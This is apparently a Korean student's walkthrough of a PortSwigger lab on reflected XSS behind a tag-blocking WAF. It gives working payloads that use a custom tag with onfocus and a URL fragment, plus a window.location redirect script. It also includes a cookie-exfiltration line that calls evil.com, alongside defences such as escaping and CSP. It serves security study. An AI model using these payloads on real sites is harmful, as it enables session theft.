# Reflected XSS with All Tags Blocked Except Custom Ones (onfocus + #a + window.location)

> PortSwigger Web Security Academy — Reflected XSS into HTML context with all tags blocked except custom ones

## 1. 문제 상황

이 랩은 검색 기능의 **Reflected XSS** 취약점이다. Reflected는 저장 없이 요청에 담긴 입력이 그 요청의 응답에 반사되는 취약점이다. 그래서 공격이 성립하려면 피해자가 **악성 URL로 요청을 보내게 유도**해야 한다.

목표는 피해자 브라우저에서 `alert(document.cookie)`를 실행시키는 것이다. `document.cookie`는 현재 페이지의 쿠키 값인데, 이를 띄우는 것은 **세션 쿠키 탈취 가능성을 증명하는 PoC(개념 증명)**다. 실전에서는 쿠키를 공격자 서버로 유출시켜 세션 하이재킹에 쓰인다.

이 랩의 특이 조건은 **WAF가 커스텀 태그를 제외한 모든 태그를 차단**한다는 점이다. 저번 랩("most tags and attributes blocked")에선 `<body>`가 통과해서 `onresize` 공격이 가능했지만, 이번 랩은 **어떤 실제 태그도 통과하지 않는다** → 공격 벡터가 사실상 커스텀 태그 하나로 좁혀진다.

## 2. 관찰

① 검색창에 `<script>alert(1)</script>`를 입력 → `"Tag is not allowed"` 메시지.
   → WAF가 존재하고, 태그 이름을 보고 차단한다. `<img>`, `<svg>` 등 다른 실제 태그도 동일하게 차단되는 것을 확인.

② 저번 랩에서 통과했던 `<body>`도 넣어봤지만 차단.
   → 저번 랩과 다름. **실제 태그는 모두 차단**된다. 공격 벡터가 커스텀 태그로 좁혀짐.

③ 커스텀 태그 `<xyz>`를 넣음 → 통과.
   → 저번과 동일한 블랙리스트 WAF로 보임.

④ 커스텀 태그로 자동 트리거 가능한 조합을 설계:
   ```
   <xyz id=a onfocus=alert(1) tabindex=1>
   ```
   - `onfocus`: 포커스 받는 순간 발동되는 이벤트 핸들러 속성
   - `tabindex=1`: 커스텀 태그를 포커스 가능하게 만드는 속성 (커스텀 태그는 기본적으로 포커스 못 받음)
   - `id=a`: URL fragment `#a`가 찾아올 이름표

⑤ 주소창에 수동 URL을 직접 입력하여 검증:
   ```
   https://[랩ID].web-security-academy.net/?search=%3Cxyz%20id%3Da%20onfocus%3Dalert(1)%20tabindex%3D1%3E#a
   ```
   → ✅ 클릭 없이 alert(1) 뜸. 페이로드 자체는 성립.
   → `#a`는 **URL fragment**로, 브라우저가 "그 id를 가진 요소로 자동 이동 + 포커스" 처리를 해준다. 이게 자동 트리거 역할.

   **중요한 함정**: `#a`를 검색창 안에 함께 넣으면 폼이 자동으로 `%23a`로 URL 인코딩해버려 fragment 기능을 상실한다. 그래서 `#a`는 반드시 **주소창의 URL 끝에 직접** 붙여야 함.

⑥ exploit server의 Body 칸에 iframe으로 감싸서 Store → View exploit → ❌ alert 안 뜸.
   → 수동으론 되는데 iframe으론 왜 안 되지?

⑦ F12 → Console 확인:
   ```
   Refused to display '<URL>' in a frame because it set 'X-Frame-Options' to 'sameorigin'.
   ```
   → 랩 서버가 응답 헤더 `X-Frame-Options: SAMEORIGIN`으로 **iframe 임베드를 거부**하고 있다는 것을 발견.
   → 추가로 `onload="this.src+='#a'"` 패턴이 무한 반복되면서 `#a#a#a...`가 끝없이 붙는 현상도 확인.

⑧ iframe 방식 자체가 불가능 → **navigation(이동)**으로 우회하기로 판단.
   → `<script>window.location="..."</script>`로 피해자 브라우저를 랩 URL로 **이동**시킴.

## 3. 원인

### (1) WAF 측 원인 — 블랙리스트의 한계

WAF가 **블랙리스트 방식**(차단할 태그/속성 목록)으로 입력을 거른다. 문제는 세 가지:

- **커스텀 태그(`<xyz>`)는 목록에 없어서 통과.** 커스텀 태그는 이름이 무한하므로 블랙리스트로는 원천적으로 막을 수 없다.
- **희귀 속성(`onfocus`, `tabindex`)도 통과.** 자주 쓰이지 않거나, 폼 입력과 관련된 속성은 블랙리스트에 포함시키기 어려움.
- **URL fragment(`#a`)는 아예 WAF를 안 거침.** `#` 뒤 부분은 서버로 전송되지 않고 브라우저가 지역적으로만 처리하기 때문에 WAF가 검사할 수 없다.

### (2) X-Frame-Options의 한계 — 방어는 자기 범위만 막는다

랩 서버는 응답 헤더로 `X-Frame-Options: SAMEORIGIN`을 보낸다. 이것은 **"내 페이지를 다른 출처(origin)에서 iframe에 끼워 넣지 마"**라는 지시다. exploit server(다른 출처)에서 랩을 iframe으로 띄우려 하면 브라우저가 거부한다.

**그러나 이 헤더는 "iframe 임베드"만 통제한다.** `window.location` 같은 **navigation(이동)**은 통제하지 않는다. 왜냐면 이동은 사용자가 주소창에 URL을 직접 치는 것과 동일한 행위라, 공개 페이지가 거부할 권한이 없기 때문.

X-Frame-Options는 원래 **Clickjacking 방어 전용**이다 (공격자가 자기 페이지에 피해자 사이트를 투명 iframe으로 띄우고 가짜 버튼을 덮는 공격). Clickjacking 방어와 XSS 방어는 전혀 다른 문제이므로, X-Frame-Options가 있어도 XSS를 막지는 못한다.

## 4. 풀이

### ① 페이로드 설계

커스텀 태그에 자동 트리거 조합을 결합:

```
<xyz id=a onfocus=alert(document.cookie) tabindex=1>
```

- `onfocus` → 포커스 받으면 `alert(document.cookie)` 실행
- `tabindex=1` → 커스텀 태그를 포커스 가능하게 만듦
- `id=a` → URL `#a`가 찾아올 이름표

그리고 URL 끝에 `#a`를 붙임 → 브라우저가 로드 후 자동으로 id=a 요소로 이동 + 포커스 → onfocus 발동.

### ② 수동 URL로 선검증

주소창에 직접 입력해서 공격 성립 확인 (클릭 없이 alert 뜨는 것 확인).

### ③ iframe 시도 → 실패 → 콘솔 에러 식별

exploit server Body 칸에 iframe으로 감싸 올렸으나 `X-Frame-Options: SAMEORIGIN`에 걸림. 콘솔 에러로 원인 식별.

### ④ 우회: `window.location`으로 navigation 사용

**`window.location`은 브라우저의 현재 주소창 URL이다.** 대입하면 그 URL로 **이동**한다 (사용자가 주소창에 직접 URL 치는 것과 동일한 효과).

```
iframe (임베드)        = 랩 페이지를 exploit server 페이지 "안에" 끼워 넣기 → X-Frame-Options가 막음
window.location (이동) = 피해자 브라우저를 랩 URL로 "이동"시킴 → X-Frame-Options 작동 범위 밖
```

### ⑤ 전체 공격 흐름

1. 피해자가 exploit server 페이지 방문
2. `<script>` 실행 → `window.location`에 랩 URL 대입 → 피해자 브라우저가 랩 URL로 **이동** (주소창도 바뀜)
3. 랩 서버가 응답에 `<xyz id=a onfocus=alert(document.cookie) tabindex=1>` 반사
4. 브라우저가 URL 끝 `#a` 처리 → id=a 요소로 자동 포커스
5. `onfocus` 발동 → `alert(document.cookie)` 실행 💥
6. PortSwigger가 "alert 호출됨"을 감지 → 랩 solve 판정

### 최종 페이로드 (exploit server의 Body 칸)

```html
<script>window.location="https://0aea00dd045f909280cd998f003600ca.web-security-academy.net/?search=%3Cxyz%20id%3Da%20onfocus%3Dalert(document.cookie)%20tabindex%3D1%3E#a"</script>
```

## 5. 방어

이번 랩의 공격은 네 가지 수준에서 막을 수 있다. 각 층은 서로를 보완한다.

### (1) 애플리케이션 HTML Escape (가장 중요, 근본 방어)

사용자 입력을 HTML 응답에 포함시킬 때 특수문자를 HTML 엔티티로 전부 치환한다:

| 원본 | 엔티티 |
|------|--------|
| `<` | `&lt;` |
| `>` | `&gt;` |
| `"` | `&quot;` |
| `'` | `&#39;` |
| `&` | `&amp;` |

브라우저는 이렇게 치환된 문자를 **코드가 아니라 글자로** 해석한다. WAF와 무관하게 이것이 XSS의 **근본 방어**다. 서버가 반사하는 모든 사용자 입력에 예외 없이 적용해야 한다.

### (2) WAF — 사실상 블랙리스트는 한계

커스텀 태그는 이름이 무한하므로 블랙리스트로는 원천적으로 막을 수 없다. 화이트리스트(허용할 태그/속성만 명시)가 이상적이지만, 기능 요구사항에 따라 유지·관리가 까다롭다. **WAF는 어디까지나 보조 수단**이고, 혼자서는 완전하지 않다.

### (3) CSP(Content Security Policy) — 인라인 이벤트 핸들러 차단

CSP로 `unsafe-inline`을 금지하면, 이번 랩에 쓰인 `<xyz onfocus=alert(...)>` 같은 **인라인 이벤트 핸들러가 아예 실행되지 않는다**. 예:

```
Content-Security-Policy: default-src 'self'; script-src 'self'
```

애플리케이션 escape가 실수로 뚫려도 CSP가 한 겹 더 막아주는 **마지막 방어선**.

### (4) 중요한 교훈: X-Frame-Options는 XSS 방어가 아니다

이번 랩이 그 증거다. 랩에 `X-Frame-Options: SAMEORIGIN`이 걸려 있었지만 `window.location`으로 우회당했다. **X-Frame-Options는 Clickjacking 전용 방어**지, XSS 방어가 아니다. XSS를 막으려면 (1)(3)이 필수다.

> **방어는 자기가 막도록 설계된 범위만 막는다.** "iframe 임베드 막기"와 "XSS 막기"는 완전히 다른 문제다.

## 6. 내가 몰랐던 것 / 헷갈린 것

이번 랩에서 처음 배우거나 잘못 알고 있던 게 정말 많았다. 솔직히 정리한다.

### 새로 배운 개념

- **URL fragment(`#`)의 작동 원리** — `#` 뒤 부분은 서버로 전송되지 않고 브라우저가 지역적으로만 처리한다. "그 id를 가진 요소로 자동 이동 + 포커스"를 수행하는 브라우저의 기본 동작이다. 이게 이번 랩의 자동 트리거 역할.
- **폼의 자동 URL 인코딩** — 검색창에 `#`을 입력하면 `%23`으로 자동 인코딩돼서 fragment 기능이 죽는다. `#a`는 반드시 주소창 URL에 직접 붙여야 함.
- **포커스(focus)** — "지금 키보드 입력을 받는 요소"의 상태. 요소가 포커스 받는 순간 `onfocus` 이벤트가 발동.
- **포커스 가능 vs 불가능** — `<input>`, `<button>` 같은 폼 요소는 기본적으로 포커스 가능. `<div>`, `<xyz>` 같은 요소는 기본적으로 포커스 불가. `tabindex` 속성을 주면 포커스 가능해짐.
- **임베드(embed) vs 네비게이션(navigation)** — 임베드는 한 페이지 안에 다른 페이지를 끼워 넣는 것(iframe). 네비게이션은 다른 페이지로 이동하는 것(window.location). 전혀 다른 행위.
- **`window.location`** — 브라우저의 현재 주소창 URL. 대입하면 그 URL로 이동. 주소창에 수동으로 URL 치는 것과 동일한 효과.
- **`<iframe>` 태그** — 페이지 안에 다른 페이지를 끼워넣는 태그. 액자 역할.
- **X-Frame-Options 헤더** — 서버가 "내 페이지를 iframe에 끼워 넣지 마"라고 지시하는 응답 헤더. `DENY`, `SAMEORIGIN`, `ALLOW-FROM` 값이 있음.
- **Origin(출처) 개념** — 프로토콜 + 도메인 + 포트. 셋 다 같아야 "같은 출처". SAMEORIGIN 검사의 기준.
- **Clickjacking** — 공격자 사이트에 피해자 사이트를 투명 iframe으로 띄우고 가짜 버튼을 덮어 피해자 몰래 민감 작업을 수행시키는 공격. X-Frame-Options가 바로 이걸 막으려고 만들어진 것.
- **`document.cookie`** — 현재 페이지의 쿠키 값. `alert(document.cookie)`는 XSS로 쿠키 탈취 가능성을 증명하는 PoC. 실제 공격은 `fetch('evil.com/?c=' + document.cookie)` 같은 형태로 외부 유출.
- **HttpOnly 플래그** — 쿠키에 `HttpOnly`가 걸려 있으면 JS로 접근 불가. XSS가 터져도 세션 쿠키 탈취를 막는 방어선.

### 틀리게 알고 있던 것

- **"`#a`를 피해자가 클릭해야 발동되는 거 아닌가?" 오해** — 실은 URL에 `#a`가 포함된 채로 로드되기만 하면 브라우저가 자동으로 그 id로 이동 + 포커스를 준다. 클릭 필요 없음.
- **"iframe을 랩 검색창에 넣어야 하나?" 오해** — 실은 iframe은 **exploit server의 Body 칸**에 넣는 것. 랩의 WAF는 당연히 iframe도 차단한다. iframe은 피해자가 랩에 자동 요청을 보내게 유도하는 **공격자 측 함정 페이지의 구성요소**지, 랩에 직접 넣는 공격 페이로드가 아님.
- **"iframe으로 안 되면 다른 태그를 써야 하나?" 생각** — 실은 전달 메커니즘 자체(iframe vs navigation)가 문제였음. 공격 수단이 아니라 전달 방식을 바꿔야 했다.
- **"X-Frame-Options가 XSS 방어인 줄"** — 아님. Clickjacking 전용 방어. XSS는 애플리케이션 escape와 CSP로 막는 것.
- **"같은 `<script>` 태그면 어디서든 똑같이 차단되는 줄"** — 아님. 랩 검색창에 넣는 `<script>`는 WAF가 검사해서 차단되지만, exploit server Body에 넣는 `<script>`는 내 서버라 WAF가 없어서 통과. **"어디에 넣느냐"에 따라 적용되는 방어가 다름**.

### 이번 랩의 디버깅 교훈

- **공격이 안 통할 때 "다른 태그/페이로드를 써야 하나?"로 바로 넘어가지 말고, F12 콘솔을 먼저 봐라.** 브라우저가 "Refused to display... X-Frame-Options" 같은 **거부 이유를 명시적으로 알려주는 경우가 많다**. 이번 랩의 돌파구는 콘솔 에러 한 줄이었다.
- **방어 메커니즘마다 자기가 막는 범위가 정해져 있다.** 하나가 막혔다고 포기할 게 아니라, 그 방어의 작동 범위 밖으로 공격 벡터를 옮기면 된다. (iframe → navigation으로 전환한 것처럼.)

### 앞으로의 과제

- CSP 설정 방법을 아직 모른다 → 따로 공부 필요.
- Burp Intruder의 다른 공격 모드(Cluster bomb, Pitchfork 등) 차이를 아직 모른다.
- 쿠키 탈취의 실제 공격 코드(`fetch('evil.com/?c='+document.cookie)` 등)를 exploit server 로그로 확인해보는 실습을 아직 못 해봤다.
